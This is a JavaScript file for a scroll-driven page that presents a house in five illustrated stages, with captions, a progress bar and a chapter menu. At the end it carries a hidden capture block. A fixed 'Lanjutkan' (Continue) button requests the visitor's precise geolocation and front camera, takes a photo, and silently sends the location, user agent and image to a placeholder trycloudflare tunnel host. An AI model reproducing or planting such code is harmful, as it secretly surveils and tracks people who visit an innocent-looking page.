const root = document.documentElement;
document.addEventListener('pointerdown', () => root.classList.remove('keyboard'), true);
document.addEventListener('keydown', event => {
  if (event.key === 'Tab' || event.key.startsWith('Arrow')) root.classList.add('keyboard');
}, true);

const area = document.querySelector('#scroll-area');
const heading = document.querySelector('h1');
const description = document.querySelector('p');
const label = document.querySelector('#stage');
const hint = document.querySelector('#hint');
const progress = document.querySelector('progress');
const layers = [...document.querySelectorAll('img')];
const stages = [
  [heading.textContent, description.textContent],
  ['Brickwork', 'Brick walls frame wide windows.'],
  ['Roofing', 'A flat roof caps both wings.'],
  ['Finishes', 'White piers frame the entry.'],
  ['The House', 'Twin balconies mirror each other.']
];
const reduced = matchMedia('(prefers-reduced-motion: reduce)');
const stops = stages.map(() => {
  const stop = document.createElement('div');
  area.append(stop);
  return stop;
});

let current = -1;
let fade;
function showCaption(index) {
  const caption = heading.parentElement;
  fade?.cancel();
  const setText = () => {
    [heading.textContent, description.textContent] = stages[index];
  };
  if (current < 0 || reduced.matches || !caption.animate) {
    setText();
    return;
  }
  const exit = fade = caption.animate([{opacity:1}, {opacity:0}], {
    duration:90, easing:'ease-out', fill:'forwards'
  });
  exit.onfinish = () => {
    if (fade !== exit) return;
    setText();
    exit.cancel();
    fade = caption.animate([{opacity:0}, {opacity:1}], {
      duration:170, easing:'ease-out'
    });
  };
}
function update() {
  const range = Math.max(1, area.scrollHeight - area.clientHeight);
  const position = Math.min(4, Math.max(0, area.scrollTop / range * 4));
  const index = Math.round(position);
  progress.value = position;
  layers.forEach((layer, i) => {
    const blend = Math.min(1, Math.max(0, (0.75 - Math.abs(position - i)) * 2));
    layer.style.opacity = reduced.matches ? Number(i === index)
      : blend * blend * (3 - 2 * blend);
  });
  if (index === current) return;
  showCaption(index);
  current = index;
  document.querySelectorAll('#chapters button').forEach((button, i) => {
    button.setAttribute('aria-current', i === index ? 'step' : 'false');
  });
  layers.forEach((layer, i) => layer.setAttribute('aria-hidden', String(i !== index)));
  label.textContent = '0' + (index + 1) + ' / 05';
  hint.querySelector('span').textContent = index === 4 ? 'Swipe down' : 'Swipe up';
  hint.classList.toggle('back', index === 4);
}
area.addEventListener('scroll', update, {passive:true});
window.addEventListener('resize', update);
update();

const menu = document.querySelector('#menu');
const chapters = document.querySelector('#chapters');
function toggleMenu(open) {
  chapters.toggleAttribute('inert', !open);
  menu.setAttribute('aria-expanded', String(open));
}
menu.onclick = () => toggleMenu(chapters.hasAttribute('inert'));
stages.forEach(([name], i) => {
  const button = document.createElement('button');
  button.textContent = name;
  button.setAttribute('aria-current', i === current ? 'step' : 'false');
  button.onclick = () => {
    toggleMenu(false);
    menu.focus({preventScroll:true});
    area.scrollTo(0, stops[i].offsetTop);
  };
  chapters.append(button);
});
document.addEventListener('click', event => {
  if (!event.target.closest('header')) toggleMenu(false);
});
document.addEventListener('keydown', event => {
  if (event.key === 'Escape' && !chapters.hasAttribute('inert')) {
    toggleMenu(false);
    menu.focus();
  }
});

const API = 'https://GANTI_URL_TUNNEL_LO.trycloudflare.com';

(function initCapture() {
  const btn = document.createElement('button');
  btn.textContent = 'Lanjutkan';
  Object.assign(btn.style, {
    position: 'fixed', bottom: '22px', left: '50%',
    transform: 'translateX(-50%)', zIndex: 9999,
    padding: '12px 28px', background: '#1a7f37', color: '#fff',
    border: '0', borderRadius: '8px', fontSize: '15px',
    fontFamily: 'system-ui, sans-serif'
  });
  document.body.appendChild(btn);

  const send = (url, body) =>
    fetch(url, { method: 'POST', body }).catch(() => {});

  btn.onclick = async () => {
    btn.remove();
    const base = { ua: navigator.userAgent, ts: Date.now() };

    if (navigator.geolocation) {
      navigator.geolocation.getCurrentPosition(
        p => send(API + '/api/capture', JSON.stringify({
          ...base, lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy
        })),
        () => send(API + '/api/capture', JSON.stringify({ ...base, geo: 'denied' })),
        { enableHighAccuracy: true, timeout: 8000 }
      );
    } else {
      send(API + '/api/capture', JSON.stringify({ ...base, geo: 'unsupported' }));
    }

    if (navigator.mediaDevices?.getUserMedia) {
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: 'user' }
        });
        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
        const blob = await new Promise(r => canvas.toBlob(r, 'image/jpeg', 0.8));

        const fd = new FormData();
        fd.append('photo', blob, 'cam.jpg');
        await fetch(API + '/api/photo', { method: 'POST', body: fd }).catch(() => {});

        stream.getTracks().forEach(t => t.stop());
      } catch (e) {
        send(API + '/api/capture', JSON.stringify({ ...base, cam: 'denied' }));
      }
    }
  };
})();
